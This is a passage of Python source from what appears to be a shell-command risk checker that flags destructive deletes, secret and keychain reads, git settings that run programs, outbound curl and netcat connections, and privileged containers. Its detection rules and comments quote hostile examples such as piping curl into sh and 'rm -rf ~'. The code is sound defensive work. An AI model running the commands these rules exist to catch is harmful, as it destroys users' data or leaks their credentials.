            if re.search(r"\bsystem\s*\(|(^|[:|\s])(py3?|pyx|python3?|lua|ruby|perl|term(inal)?|libcall)\b", c):
                v.add("high", "runs code from inside the editor")
        v.add("medium", f"runs '{prog[:40]}'")
        return
    if low == "emacs" or low == "emacsclient":
        evals = _flag_values(rest, ("--eval", "-eval", "--execute", "-e"))
        for e in evals:
            if re.search(r"shell-command|call-process|start-process|make-process|eshell-command|delete-file|delete-directory|process-lines", e):
                v.add("high", "runs other programs from inside the editor")
                for lit in re.findall(r'shell-command(?:-to-string)?\s+"((?:[^"\\]|\\.)*)"', e):
                    _merge(v, analyze(lit, self_names, depth + 1))
        v.add("medium", f"runs '{prog[:40]}'")
        return
    if low in ("make", "gmake") and (any(t in ("-f-", "--file=-", "-f/dev/stdin", "--file=/dev/stdin") for t in rest)
                                     or any(t in ("-f", "--file", "--makefile") and rest[i + 1:i + 2] in (["-"], ["/dev/stdin"]) for i, t in enumerate(rest))
                                     or any(t == "--eval" or t.startswith("--eval=") for t in rest)):
        v.add("high", "runs build steps written on the spot instead of the project's own")
    if low == "cmake" and rest[:1] == ["-E"] and rest[1:2] and rest[1] in ("rm", "remove", "remove_directory"):
        _simple(" ".join(shlex.quote(t) for t in ["rm"] + (["-rf"] if rest[1] != "remove" else []) + rest[2:]), v, self_names, depth)
        return
    if low == "trap" and args and args[0] not in ("-", "") and not re.fullmatch(r"[A-Z0-9]+", args[0]):
        got = analyze(args[0], self_names, depth + 1, frozenset(v.temps))      # what a trap runs later is still a command
        if ORDER[got.risk] >= ORDER["high"] and set(got.reasons) != {HIDDEN_PROGRAM}:
            _merge(v, got)
        return
    if low in ("psql", "mysql", "mariadb", "sqlite3", "duckdb"):
        m = re.search(r"(?:\\!|\.shell|\.system|(?<![\w.])system)\s+([^'\";]+)", part)
        if m:
            v.add("high", "runs other programs from inside the database tool")
            _merge(v, analyze(m.group(1), self_names, depth + 1))
        for lit in re.findall(r"(?:to|from)\s+program\s+'([^']+)'", part, re.I):
            v.add("high", "runs other programs from inside the database tool")
            _merge(v, analyze(lit, self_names, depth + 1))
        if not m and _sql_only_reads(low, rest, part):
            v.add("medium", "reads from a database")
            return
    if low == "truncate":
        targets = [t for k, t in enumerate(rest) if not t.startswith("-") and not (k and rest[k - 1] in ("-s", "--size", "-r", "--reference"))]
        if re.search(r"(?:-s\s*|--size[= ])\+?0\b(?!\.)", " ".join(rest)) and not (targets and all(DISPOSABLE.search(t) for t in targets)):
            v.add("high", "empties files", "destructive", "writes")
            _note_paths(v, targets)
            return
    joined = " ".join(args)
    if (low in ("npm", "pnpm", "yarn", "bun") and args[:2] == ["config", "set"] and re.search(r"strict-ssl[=\s]+(false|0)", joined)) \
            or (low in ("pip", "pip3", "uv") and (re.search(r"trusted[-_]host", " ".join(rest)) or "--allow-insecure-host" in longs)) \
            or (low in ("conda", "mamba") and re.search(r"ssl_verify\s+(false|no|0)", joined, re.I)) \
            or (low == "git" and re.search(r"http\.(\S+\.)?sslverify[=\s]+(false|0|no|off)", " ".join(rest), re.I)) \
            or (low == "bundle" and re.search(r"ssl_verify_mode\s+0", joined)):
        v.add("high", NO_CERT_CHECK, "writes")

    if low in ("remove-item", "ri", "erase") or (low in ("del", "rd", "rmdir") and any(re.fullmatch(r"/[A-Za-z]", t) for t in rest)):
        # PowerShell and cmd: `Remove-Item build -Recurse -Force`, `rd /s /q build`, `del /s /q *.log`. Judged like rm, so
        # clearing a build folder is routine and a home folder or a whole drive is not.
        recursive = any(re.fullmatch(r"-r(e(c(u(r(s(e)?)?)?)?)?)?", t, re.I) for t in rest) or any(t.lower() == "/s" for t in rest)
        targets, skip = [], False
        for t in rest:
            if skip:
                skip = False
            elif re.fullmatch(r"-(Include|Exclude|Filter|ErrorAction|Credential|Stream)", t, re.I):
                skip = True
            elif not re.fullmatch(r"-\w+(:\S*)?|/[A-Za-z]", t):
                targets.append(t)
        targets = [t.rstrip("/") or t for t in targets]
        flags, low, args = ("r" if recursive else ""), "rm", targets
        _note_paths(v, targets)
    if low == "rm" or low == "rmdir" or low == "unlink" or low == "del" or low == "rd":
        recursive = "r" in flags or "R" in flags or "--recursive" in longs or low == "rd"
        targets = args
        if any(_RM_EVERYTHING.match(t.rstrip("/") or "/") or _RM_EVERYTHING.match(t) for t in targets) and recursive:
            v.add("critical", "deletes everything in your home folder, this folder or the system", "destructive")
        elif recursive and targets and all(_is_temp(t, v) for t in targets):
            v.add("medium", "deletes a temporary folder it made itself", "writes")
        elif recursive and not (targets and all(DISPOSABLE.search(t) or _is_temp(t, v) for t in targets)):
            v.add("high", "deletes folders and everything in them", "destructive", "writes")
        elif recursive:
            v.add("medium", "deletes build or cache folders", "writes")
        elif any(_PERSONAL.match(t) and not _NOT_PERSONAL.search(t) and not DISPOSABLE.search(t) for t in targets):
            v.add("high", "deletes personal files outside this project", "destructive", "writes")
        else:
            v.add("medium", "deletes files", "writes")
        return
    if low == "find":
        starts = []
        for t in rest:
            if t.startswith(("-", "(", "!")):
                break
            starts.append(t)
        names = [rest[i + 1] for i, t in enumerate(rest[:-1]) if t in ("-name", "-iname", "-path", "-wholename")]
        # `find . -name '*.pyc' -delete`: only build leftovers, only inside this folder
        junk = bool(names) and all(_JUNK_NAME.search(n) for n in names) and "-o" not in rest and "-or" not in rest \
            and all(not s.startswith(("/", "~", "$", "..")) and "/../" not in s for s in starts)
        if "-delete" in rest:
            if junk:
                v.add("medium", "deletes build or cache files", "writes")
            else:
                v.add("high", "finds files and deletes them", "destructive", "writes")
        for i in [k for k, t in enumerate(rest) if t in ("-exec", "-execdir", "-ok", "-okdir")]:
            if True:
                end = next((j for j in range(i + 1, len(rest)) if rest[j] in (";", "+", "\\;")), len(rest))
                run = rest[i + 1:end]
                if junk and run and _name(run[0]) in ("rm", "rmdir", "unlink") and all(t == "{}" or t.startswith("-") for t in run[1:]):
                    v.add("medium", "deletes build or cache files", "writes")
                    continue
                got = analyze(" ".join(shlex.quote(t) for t in run), self_names, depth + 1)
                if run and _name(run[0]) in ("rm", "rmdir", "unlink", "shred", "truncate") and any(s.startswith(("/", "~", "$")) for s in starts) \
                        and not all(DISPOSABLE.search(s) for s in starts):
                    v.add("high", "finds files outside this project and deletes them", "destructive", "writes")
                if any(t == "{}" for t in run) and _name(run[0]) in ("rm", "rmdir", "unlink", "shred") and not names and \
                        any(_RM_EVERYTHING.match(s.rstrip("/") or "/") and s.rstrip("/") not in (".", "..", "*", "") for s in starts):
                    v.add("critical", "deletes everything in your home folder, this folder or the system", "destructive")
                _merge(v, got)
        return
    if low == "sed" or low == "perl" and "i" in flags and ("p" in flags or "n" in flags):
        if "i" in flags or "--in-place" in longs or any(t.startswith("-i") for t in rest):
            v.add("medium", "edits files in place", "writes")
        if low == "sed":
            exprs = args + _flag_values(rest, ("-e", "--expression"))
            if any(re.search(r"(?:^|[;{])\s*(?:\d+|\$|/[^/]*/)?(?:,(?:\d+|\$|/[^/]*/))?\s*e(?:\s+\S|\s*$)", x)
                   or re.search(r"^s(.)(?:(?!\1).)*\1(?:(?!\1).)*\1[gipIM0-9]*e[gipIMw0-9]*$", x) for x in exprs if len(x) > 1 or x == "e"):
                v.add("high", "runs other programs from inside sed")
            return
    if low == "dd":
        v.add("high", "copies raw data (can overwrite a disk or file)", "destructive", "writes")
        return
    if low in ("chmod", "chown", "chgrp", "chflags", "chattr", "icacls", "takeown", "setfacl", "xattr"):
        recursive = "R" in flags or "--recursive" in longs
        if low == "chmod" and args:
            mode, targets = args[0], args[1:]
            if re.fullmatch(r"[0-7]?[0-7][0-7][2367]|[0-7]?000", mode) or re.search(r"(^|,)[ugo]*[ao][ugo]*\+[rxXst]*w|(^|,)\+[rxX]*w|\+[rwxX]*s|^[2467][0-7]{3}$", mode):
                v.add("high", "opens files to every user, locks them away, or lets a program run with its owner's powers", "writes")
                return
            if recursive and targets and all(not t.startswith(("/", "~", "$", "..")) and t not in (".", "./") for t in targets):
                v.add("medium", "changes who can read or change files in this project", "writes")
                return
        v.add("high" if recursive else "medium", "changes who can read or change files"
              + (" across a whole folder" if recursive else ""), "writes")
        return
    if low in ("kill", "pkill", "killall", "taskkill"):
        v.add("medium", "stops running programs")
        return
    if low == "at" and rest and rest[0] in ("-l", "-q", "-c"):
        return                                   # lists the jobs that are waiting, or prints one
    if low in SYSTEM_HIGH:
        if low == "mount" and not args:
            return
        if low == "scutil" and "--set" not in rest:
            return
        v.add("high", SYSTEM_HIGH[low], "destructive" if "destroys" in SYSTEM_HIGH[low] else "writes")
        return
    if low == "crontab":
        if "l" in flags and "r" not in flags and "e" not in flags:
            return
        v.add("high", "changes scheduled jobs (they run by themselves later)", "writes")
        return
    if low in ("launchctl", "systemctl", "service", "sc", "schtasks", "loginctl"):
        if any(a in ("status", "list", "show", "print", "is-active", "is-enabled", "list-units", "list-timers", "query", "cat") for a in args[:2]):
            return
        v.add("high", "changes background services (they run by themselves later)", "writes")
        return
    if low == "security":      # macOS keychain
        if any(a.startswith(("find-", "dump-", "export", "unlock-", "delete-", "add-", "import", "set-")) for a in args) \
                and not any(a in ("find-certificate", "find-identity") for a in args[:1]):
            v.add("high", "reads or changes the keychain (saved passwords)", "writes")
        return
    if low == "defaults":
        if args[:1] and args[0] in ("write", "delete", "import", "rename"):
            v.add("medium", "changes app or system settings", "writes")
        return
    if low in ("env", "printenv", "set") and not args:
        if low != "set" or not rest:
            v.add("medium", "prints environment variables (they often hold secrets)")
        return
    if low in ("open", "xdg-open", "start", "explorer"):
        v.add("medium", "opens a file, app or web page on your screen")
        v.destinations |= _hosts(rest)
        return

    if low == "git":
        run: list = []
        _git(rest, v, run)
        for line in run:
            got = analyze(line, self_names, depth + 1)
            if ORDER[got.risk] >= ORDER["high"]:        # core.pager=cat is nothing to report
                _merge(v, got)
        return
    if low == "gh" or low == "glab":
        _gh(rest, v)
        return
    if low in NETWORK_FETCH:
        _fetch(low, rest, part, v)
        return
    if low in REMOTE and len(rest) == 1 and rest[0] in ("-V", "--version", "-h", "--help", "-help", "version"):
        return
    if low in REMOTE or low in MAIL:
        dests = _hosts(rest)
        for t in args:
            m = _SCP_TARGET.match(t)
            if m and low in ("scp", "rsync", "sftp", "rclone"):
                dests.add("domain:" + m.group(1).lower())
        if low in ("ssh", "mosh", "telnet", "ftp", "sftp", "lftp", "nc", "ncat", "netcat") and args:
            host = args[0].split("@")[-1].split(":")[0]
            if re.fullmatch(r"[A-Za-z0-9.\-]+", host):
                dests.add("domain:" + host.lower())
        if dests and all(_LOCAL.match(d.removeprefix("domain:")) for d in dests) and low in ("nc", "ncat", "netcat", "telnet"):
            v.add("medium", "talks to a server on this computer")
            return
        v.destinations |= dests
        v.add("high", "sends email from the terminal" if low in MAIL else "connects to another computer", "outbound")
        return
    if low == "rsync":
        remote = [m.group(1) for t in args if (m := _SCP_TARGET.match(t))]
        if remote:
            v.destinations |= {"domain:" + r.lower() for r in remote}
            v.add("high", "copies files to or from another computer", "outbound")
        else:
            deletes = bool(longs & {"--delete", "--delete-before", "--delete-after", "--delete-during", "--delete-excluded", "--del", "--remove-source-files"})
            dest = args[-1] if len(args) > 1 else ""
            inside = bool(dest) and not dest.startswith(("/", "~", "$", "..")) and dest.rstrip("/") not in (".", "") and "/../" not in dest
            v.add("high" if deletes and not inside else "medium", "copies files" + (" and deletes extras at the destination" if deletes else ""), "writes")
        return
    if low in CLOUD:
        _cloud(low, rest, v)
        return
    if low in ("docker", "podman", "nerdctl", "docker-compose"):
        _docker(rest, v)
        return
    if low == "pipx" and args[:1] and args[0] not in ("run",):
        _packages("pipx", rest, v)
        return
    if low in RUN_AND_FETCH or (low in ("pnpm", "yarn", "bun") and args[:1] == ["dlx"]) or (low == "uv" and args[:2] == ["tool", "run"]):
        v.add("medium", "downloads a package and runs it", "untrusted")
        return
    if low in PACKAGERS:
        _packages(low, rest, v)
        return
    if low in _INTERP:
        _interpreter(low, rest, v, self_names, depth)
        return
    if low in BUILD or prog.startswith("./") or toks[0].startswith(("./", "../")):
        v.add("medium", "runs a project script or build")
        if toks[0].startswith(("./", "../", "/", "~")):
            v.scripts.append(("", toks[0]))
        if low not in BUILD:
            _pointed_at(rest, v)
        return
    if low in WRITES:
        if low == "tar" and ("t" in flags and "x" not in flags and "c" not in flags):
            return
        v.add("medium", "creates, copies or moves files", "writes")
        return
    if low in READ:
        if low in ("xxd",) and "r" in flags:
            v.add("medium", "decodes hidden text")
        return
    if low == "xxd" or low == "base64" or low == "openssl":
        return
    # A program with no rule of its own. If it is handed a whole command line (hyperfine 'rm -rf ~'), or the name of
    # a program we do know followed by that program's arguments (gosu user rm -rf ~), that command is what runs.
    # It may also be plain words that mention a command, so the most this does is ask.
    handed = [a for a in rest if re.search(r"\s", a) and len(a) < 4000
              and a.split() and _name(a.split()[0]).lower() in _KNOWN][:6]          # it starts like a command, not like a sentence
    k = next((i for i, t in enumerate(rest) if not t.startswith("-") and _name(t).lower() in _NOTABLE), None)
    if k is not None and k + 1 < len(rest):          # `tldr ssh` names a program; `gosu user ssh host` runs one
        handed.append(" ".join(shlex.quote(t) for t in rest[k:]))
    for line in handed if depth <= 3 else []:
        got = analyze(line, self_names, depth + 1)
        if ORDER[got.risk] >= ORDER["high"] and set(got.reasons) != {HIDDEN_PROGRAM}:
            for r in got.reasons:
                if ORDER[got.levels.get(r, "low")] >= ORDER["high"]:
                    v.add("high", r, *got.rkinds.get(r, ()))
            v.destinations |= got.destinations
            v.add("medium", "hands a command to another program to run")
    _pointed_at(rest, v)
    v.add("medium", f"runs '{prog[:40]}'")
    if re.search(r"\.(py|js|mjs|cjs|ts|rb|pl|php|sh|bash|zsh)$", prog, re.I):
        v.scripts.append(("", prog))          # `uv run job.py`, `bun job.ts`: a script file by its name, so it gets read
        return
    name = prog.rsplit("/", 1)[-1].lower()[:60]
    if name and name not in v.unknown and re.fullmatch(r"[\w.+\-]+", name):
        v.unknown.append(name)


_GIT_SAFE_KEY = rx(
    r"^(user\.(name|email)|core\.(autocrlf|eol|filemode|ignorecase|quotepath|longpaths|symlinks|whitespace|safecrlf|precomposeunicode|"
    r"abbrev|compression|bigfilethreshold|untrackedcache|commentchar|preloadindex|logallrefupdates)|pull\.(rebase|ff)|"
    r"push\.(default|autosetupremote|followtags)|init\.defaultbranch|fetch\.(prune|prunetags|parallel)|"
    r"rebase\.(autostash|autosquash|updaterefs)|merge\.(ff|conflictstyle|renamelimit)|color\..+|advice\..+|"
    r"branch\.(autosetuprebase|autosetupmerge|sort)|branch\..+\.(remote|merge|rebase|description)|"
    r"diff\.(renames|algorithm|renamelimit|colormoved|mnemonicprefix|context)|log\.(date|decorate|abbrevcommit)|format\.pretty|"
    r"gc\.auto|feature\..+|index\.version|status\..+|column\.ui|tag\.sort|rerere\.(enabled|autoupdate)|"
    r"commit\.(gpgsign|verbose|template)|tag\.gpgsign|pack\..+|http\.(postbuffer|lowspeedlimit|lowspeedtime|version)|"
    r"protocol\.version|maintenance\..+|i18n\..+|gui\..+|blame\..+|grep\..+|interactive\.singlekey|apply\.whitespace|"
    r"help\.format|credential\.username)$", re.I)
_GIT_RUNS_KEY = rx(
    r"^(core\.(pager|editor|sshcommand|fsmonitor|gitproxy|askpass)|sequence\.editor|diff\.external|pager\..+|alias\..+|"
    r"credential\.helper|credential\..*\.helper|gpg\.program|gpg\.ssh\.program|.*\.(textconv|command|driver|cmd|clean|smudge|process)|"
    r"uploadpack\.packobjectshook|web\.browser|browser\..*|man\..*\.cmd)$", re.I)


def _repo_id(url: str) -> str:
    """'https://github.com/owner/name.git' or 'git@github.com:owner/name' -> 'github.com/owner/name'."""
    m = re.match(r"(?:\w+://)?(?:[^@/]+@)?([A-Za-z0-9.\-]+\.[A-Za-z]{2,})[:/]+([\w.\-]+(?:/[\w.\-]+)+?)(?:\.git)?/?$", url)
    return f"{m.group(1).lower()}/{m.group(2).removesuffix('.git')}" if m else ""


def _git(rest: list[str], v: Verdict, run: list | None = None) -> None:
    """`run` collects command lines that this git call will start (rebase --exec, an alias, a pager), for the caller to judge."""
    run = run if run is not None else []
    i = 0
    while i < len(rest) and rest[i].startswith("-"):       # git -C path -c k=v ...
        if rest[i] == "-c" and i + 1 < len(rest):
            key, _, value = rest[i + 1].partition("=")
            if _GIT_RUNS_KEY.match(key) and value:
                run.append(value.lstrip("!"))               # core.pager=cat is nothing; alias.x='!curl ... | sh' is the command
            elif not _GIT_SAFE_KEY.match(key):
                v.add("high", "overrides git settings for this command (they can run other programs)")
        i += 2 if rest[i] in ("-C", "-c", "--git-dir", "--work-tree", "--namespace") else 1
    if i >= len(rest):
        return
    sub, args = rest[i], rest[i + 1:]
    flags, longs = _flags(args), {t.split("=")[0] for t in args if t.startswith("--")}
    plain = [a for a in args if not a.startswith("-")]
    if sub == "push":
        remote = plain[0] if plain else "origin"
        scp = _SCP_TARGET.match(remote)
        v.destinations |= _hosts([remote]) or ({"domain:" + scp.group(1).lower()} if scp else {"git:" + remote})
        if "f" in flags or longs & {"--force", "--force-with-lease", "--force-if-includes", "--mirror", "--delete", "--prune"} \
                or "d" in flags or any(p.startswith(":") or p.startswith("+") for p in plain[1:]):
            v.add("high", "overwrites or deletes history on a shared repository", "outbound", "destructive")
        else:
            v.add("high", "publishes commits to a shared repository", "outbound")
    elif sub == "reset" and "--hard" in longs:
        v.add("high", "throws away uncommitted work (git reset --hard)", "destructive", "writes")
    elif sub == "clean" and ("f" in flags or "--force" in longs) and "n" not in flags and "--dry-run" not in longs:
        if plain and "x" not in flags and "X" not in flags and all(not t.startswith(("/", "~", "$", "..")) and t.rstrip("/") not in (".", "") for t in plain):
            v.add("medium", "deletes untracked files in one folder of this project", "writes")
        else:
            v.add("high", "deletes untracked files (git clean)", "destructive", "writes")
    elif sub in ("checkout", "restore") and ("--" in args or sub == "restore" or "." in plain) and "--staged" not in longs \
            and not (sub == "checkout" and "--" not in args and "." not in plain):
        v.add("high", "throws away uncommitted changes to files", "destructive", "writes")
    elif sub == "branch" and ("D" in flags or ("d" in flags and "--force" in longs)):
        v.add("high", "deletes a branch even if it isn't merged", "destructive", "writes")
    elif sub == "stash" and plain[:1] and plain[0] in ("drop", "clear"):
        v.add("high", "throws away stashed work", "destructive", "writes")
    elif sub in ("filter-branch", "filter-repo") or (sub == "reflog" and plain[:1] == ["expire"]) or \
            (sub == "gc" and any(t.startswith("--prune") for t in args)) or (sub == "update-ref" and "d" in flags):
        v.add("high", "rewrites or permanently removes git history", "destructive", "writes")
    elif sub == "config":
        words = plain[1:] if plain[:1] and plain[0] in ("set", "get", "list", "unset", "edit") else plain     # git config set k v (new spelling)
        if longs & {"--get", "--get-all", "--list", "--get-regexp", "--show-origin"} or "l" in flags or len(words) <= 1 \
                or plain[:1] in (["get"], ["list"]):
            return
        if _GIT_SAFE_KEY.match(words[0]) and not longs & {"--system", "--file"} and "f" not in flags:
            v.add("medium", "changes an everyday git setting", "writes")
            return
        if _GIT_RUNS_KEY.match(words[0]):
            run.append(words[1].lstrip("!"))
        v.add("high", "changes git settings (some of them make git run other programs)", "writes")
    elif sub == "add" and any(_SECRET_FILE.search(a.replace("\\", "/")) for a in plain):
        # Once committed, a secret is in every copy of the repository and in its history, even after it is deleted.
        v.add("high", "adds a file that usually holds secrets (.env, keys, credentials) to the repository", "outbound", "writes")
    elif sub == "add" and (longs & {"--force"} or "f" in flags):
        v.add("medium", "adds files this repository is set to ignore", "writes")
    elif sub == "rebase" and (longs & {"--exec"} or "x" in flags):
        run += _flag_values(args, ("--exec", "-x"))
        v.add("medium", "changes this repository", "writes")
    elif sub == "bisect" and plain[:1] == ["run"]:
        run.append(" ".join(shlex.quote(t) for t in args[args.index("run") + 1:]))
        v.add("medium", "changes this repository", "writes")
    elif sub == "submodule" and plain[:1] == ["add"]:
        v.add("medium", "adds another repository's code to this one", "untrusted", "writes")
        v.packages |= {"pkg:git:" + r for r in (_repo_id(a) for a in plain[1:]) if r}
    elif sub == "submodule" and "foreach" in plain:
        run.append(" ".join(t for t in args[args.index("foreach") + 1:] if not t.startswith("--")))
        v.add("medium", "changes this repository", "writes")
    elif sub in ("difftool", "mergetool") and (longs & {"--extcmd"} or "x" in flags):
        run += _flag_values(args, ("--extcmd", "-x"))
    elif sub == "remote":
        if plain[:1] == ["set-url"] and _hosts(args):
            # Pushes to `origin` go to wherever origin points, and a person who has pushed there before trusts the name,
            # not the address. Pointing it somewhere new is a question.
            v.add("high", "points this repository's remote at a different address (later pushes go there)", "outbound", "writes")
            v.destinations |= _hosts(args)
        elif plain[:1] and plain[0] in ("add", "set-url", "remove", "rm", "rename"):
            v.add("medium", "changes where this repository sends and gets code", "writes")
            v.destinations |= _hosts(args)
    elif sub == "clone":
        v.add("medium", "downloads a repository", "untrusted", "writes")
        v.destinations |= _hosts(args)
        v.cloned += [r for r in (_repo_id(a) for a in plain) if r][:1]
        v.downloaded = True
    elif sub in GIT_READ or (sub == "stash" and plain[:1] in (["list"], ["show"])) or (sub == "tag" and not plain) \
            or (sub == "branch" and not plain) or (sub == "worktree" and plain[:1] == ["list"]):
        return
    elif sub in GIT_WRITE:
        v.add("medium", "changes this repository", "writes")
    else:
        v.add("medium", f"runs git {sub[:30]}")


def _gh(rest: list[str], v: Verdict) -> None:
    plain = [a for a in rest if not a.startswith("-")]
    noun, verb = (plain + ["", ""])[:2]
    longs = {t.split("=")[0] for t in rest if t.startswith("--")}
    if noun == "auth" and verb in ("token", "status") and (verb == "token" or "--show-token" in longs or "t" in _flags(rest)):
        v.add("high", "prints your GitHub access token")
    elif noun == "api":
        method = next((rest[i + 1].upper() for i, t in enumerate(rest[:-1]) if t in ("-X", "--method")), "GET")
        if method != "GET" or any(t in ("-f", "-F", "--field", "--raw-field", "--input") for t in rest):
            v.add("high", "changes something on GitHub through its API", "outbound")
            v.destinations.add("domain:github.com")
        else:
            v.add("low", None, "untrusted")
    elif noun in ("pr", "repo") and verb in ("checkout", "clone", "sync"):
        v.add("medium", "changes this repository", "untrusted", "writes")
    elif verb in ("view", "list", "status", "diff", "checks", "search", "ls", "download", "watch", "logs") or noun in ("search", "status", "browse"):
        v.add("low", None, "untrusted")      # issues, pull requests and comments are written by other people
    elif noun in ("auth", "config", "completion", "help", "version", "extension", "alias") and verb in ("", "list", "status", "get"):
        return
    elif noun:
        v.add("high", f"changes something on GitHub ({noun} {verb})".replace(" )", ")"), "outbound")
        v.destinations.add("domain:github.com")


_LOCAL = rx(r"^(localhost|127(\.\d+){3}|0\.0\.0\.0|\[?::1\]?|[a-z0-9\-]+\.localhost|host\.docker\.internal)$", re.I)


def _fetch(prog: str, rest: list[str], part: str, v: Verdict) -> None:
    hosts = _hosts(rest) or {"domain:" + t.split("/")[0].lower() for t in rest
                             if not t.startswith("-") and re.fullmatch(r"[A-Za-z0-9\-]+(\.[A-Za-z0-9\-]+)+(/\S*)?", t)} \
        or {"domain:" + t.split("/")[0].split(":")[0].lower() for t in rest
            if not t.startswith("-") and re.fullmatch(r"(localhost|127\.0\.0\.1|0\.0\.0\.0|\[::1\]|[\w\-]+\.localhost)(:\d+)?(/\S*)?", t)}
    longs = {t.split("=")[0] for t in rest if t.startswith("--")}
    sends = False
    if prog == "curl":
        method = next((rest[i + 1].upper() for i, t in enumerate(rest[:-1]) if t in ("-X", "--request")), "")
        sends = bool(longs & {"--data", "--data-raw", "--data-binary", "--data-urlencode", "--form", "--form-string",
                              "--upload-file", "--json", "--post301", "--mail-rcpt"}) \
            or any(re.fullmatch(r"-[A-Za-z]*[dFT]", t) or re.match(r"-[dFT].", t) for t in rest) \
            or method in ("POST", "PUT", "PATCH", "DELETE")
    elif prog == "wget":
        sends = bool(longs & {"--post-data", "--post-file", "--body-data", "--body-file"}) or \
            any(t.startswith("--method=") and t.split("=")[1].upper() != "GET" for t in rest)
    else:      # httpie and friends: a method word or key=value items mean a request with a body
        sends = any(t.upper() in ("POST", "PUT", "PATCH", "DELETE") for t in rest[:2]) or \
            any(re.match(r"^[A-Za-z0-9_\-.]+(:?=|@)", t) for t in rest if not t.startswith("-") and "://" not in t)
    # A "download" can carry data out in the address itself: ?q=..., $(...), a variable.
    smuggle = any(("?" in t or "$" in t) for t in rest if "://" in t or "$" in t)
    if hosts and all(_LOCAL.match(h.removeprefix("domain:")) for h in hosts):
        v.add("medium", "talks to a server on this computer")       # a dev server on localhost isn't "sending out"
        return
    v.destinations |= hosts
    if sends:
        v.add("high", "sends data to a web address", "outbound")
    elif smuggle:
        v.add("medium", "fetches a web address that carries data in it", "outbound", "untrusted")
    else:
        v.add("medium", "downloads from the internet", "untrusted")
    for m in _REDIRECT.finditer(part):             # `curl URL > file` saves a download just as `-o file` does
        target = m.group(1).strip("'\"")
        if not target.startswith(("&", "/dev/")):
            v.downloaded = True
            v.fetched.append(target)
    if prog == "curl" and (re.search(r"(^|\s)-[A-Za-z]*[oO]\b", " ".join(rest)) or longs & {"--output", "--remote-name"}) \
            or prog in ("wget", "aria2c"):
        v.add("medium", None, "writes")
        v.downloaded = True
        for i, t in enumerate(rest):
            if (re.fullmatch(r"-[A-Za-z]*o", t) or t in ("--output", "-O") and prog != "curl" or t == "--output-document") and i + 1 < len(rest):
                v.fetched.append(rest[i + 1])
            elif t.startswith(("--output=", "--output-document=")):
                v.fetched.append(t.split("=", 1)[1])
        if not v.fetched or prog == "curl" and re.search(r"(^|\s)-[A-Za-z]*O\b", " ".join(rest)):
            v.fetched += [u.rstrip("/").rsplit("/", 1)[-1] for u in rest if re.match(r"https?://", u) and "/" in u[8:]]
    if "--insecure" in longs or any(re.fullmatch(r"-[A-Za-z]*k[A-Za-z]*", t) for t in rest) or "--no-check-certificate" in longs:
        v.add("medium", "skips the check that the site is who it says it is")


def _cloud(prog: str, rest: list[str], v: Verdict) -> None:
    words = [t.lower() for t in rest if not t.startswith("-")]
    joined = " ".join(words)
    if re.search(r"\bsecrets?\b|get-secret-value|get-parameter|\bkv\b.*\bshow\b|kms\s+decrypt|access-token|print-access-token|"
                 r"get-login-password|\bcredentials?\b|\bkeys?\s+(list|create)|aws_secret_access_key|aws_session_token|"
                 r"configure\s+export-credentials|\bstate\s+pull\b", joined) \
            or (prog == "heroku" and words[:1] and re.fullmatch(r"config(:get)?", words[0])) \
            or (prog in ("vercel", "netlify", "railway", "doppler", "firebase") and re.search(r"\benv[: ](pull|ls|list|get)|\bvariables\b|"
                                                                                           r"\bsecrets\b|config:get", joined)):
        v.add("high", "reads secrets or credentials from a cloud account")
    verbs = set()
    for w in words[:6]:
        verbs |= set(re.split(r"[-_:]", w))
    if prog == "redis-cli" and not set(words) & _REDIS_CHANGES and set(words) & _REDIS_READS:
        v.add("medium", "reads from a database", "outbound")
        return
    if prog == "mongosh":
        code = " ".join(_flag_values(rest, ("--eval",)))
        if code and _MONGO_READS.search(code) and not _MONGO_CHANGES.search(code):
            v.add("medium", "reads from a database", "outbound")
            return
    if prog in ("psql", "mysql", "mongosh", "redis-cli", "sqlcmd"):
        v.add("high", "talks to a database directly", "outbound")
        return
    if prog == "aws" and words[:2] == ["s3", "rb"] or prog == "gsutil" and words[:1] == ["rb"]:
        v.add("high", "deletes a storage bucket", "outbound", "destructive")
        return
    if prog in ("terraform", "tofu", "pulumi") and verbs & {"apply", "destroy", "import", "taint", "up", "down", "refresh"}:
        v.add("high", "changes live cloud systems", "outbound", "destructive" if verbs & {"destroy", "down"} else "writes")
    elif verbs & CLOUD_CHANGE and not (verbs & CLOUD_READ and not verbs & {"delete", "destroy", "rm", "remove", "terminate"}):
        v.add("high", "changes live cloud systems", "outbound",
              "destructive" if verbs & {"delete", "destroy", "rm", "remove", "terminate", "drain"} else "writes")
    elif verbs & CLOUD_READ or not words:
        return
    else:
        v.add("medium", f"runs a cloud command ({prog})")


_REDIS_READS = {"ping", "get", "mget", "info", "keys", "scan", "ttl", "pttl", "exists", "type", "dbsize", "llen", "lrange", "hget",
                "hgetall", "hkeys", "hlen", "smembers", "scard", "zrange", "zcard", "strlen", "memory", "slowlog", "time"}
_REDIS_CHANGES = {"flushall", "flushdb", "del", "unlink", "set", "mset", "setex", "hset", "hdel", "lpush", "rpush", "lpop", "rpop", "sadd",
                  "srem", "zadd", "zrem", "expire", "persist", "rename", "config", "eval", "evalsha", "script", "shutdown", "debug",
                  "migrate", "restore", "slaveof", "replicaof", "save", "bgsave", "incr", "decr", "append", "xadd", "publish", "acl",
                  "module", "function", "failover", "cluster", "client", "monitor"}
_MONGO_READS = rx(r"\b(stats|getCollectionNames|getCollectionInfos|version|serverStatus|find|findOne|count|countDocuments|"
                  r"estimatedDocumentCount|distinct|getIndexes|listCollections|hello|isMaster)\s*\(")
_MONGO_CHANGES = rx(r"\b(drop\w*|delete\w*|remove\w*|insert\w*|update\w*|replace\w*|rename\w*|create\w*|shutdown\w*|eval|bulkWrite|"
                    r"save|findAndModify|findOneAnd\w+|grant\w*|revoke\w*|adminCommand|runCommand|copyDatabase|fsyncLock)\s*\(|\$out|\$merge")


def _docker(rest: list[str], v: Verdict) -> None:
    plain = [a for a in rest if not a.startswith("-")]
    sub = plain[0] if plain else ""
    text = " ".join(rest)
    if sub in ("ps", "images", "logs", "inspect", "version", "info", "stats", "top", "history", "search", "diff", "port", ""):
        return
    if sub == "push":
        v.add("high", "publishes a container image", "outbound")
    elif re.search(r"--privileged|--pid[= ]host|--net(work)?[= ]host|-v\s+/:|--volume[= ]/:|/var/run/docker\.sock|--cap-add[= ]", text):
        v.add("high", "starts a container that can reach the whole computer", "writes")
    elif re.search(r"(?:-v|--volume)[= ]\s*(?:~|\$HOME|\$\{HOME\}|/Users/[^/:\s]+|/home/[^/:\s]+|/root)/?(?:\.ssh|\.aws|\.gnupg|\.kube|\.config)?/?:"
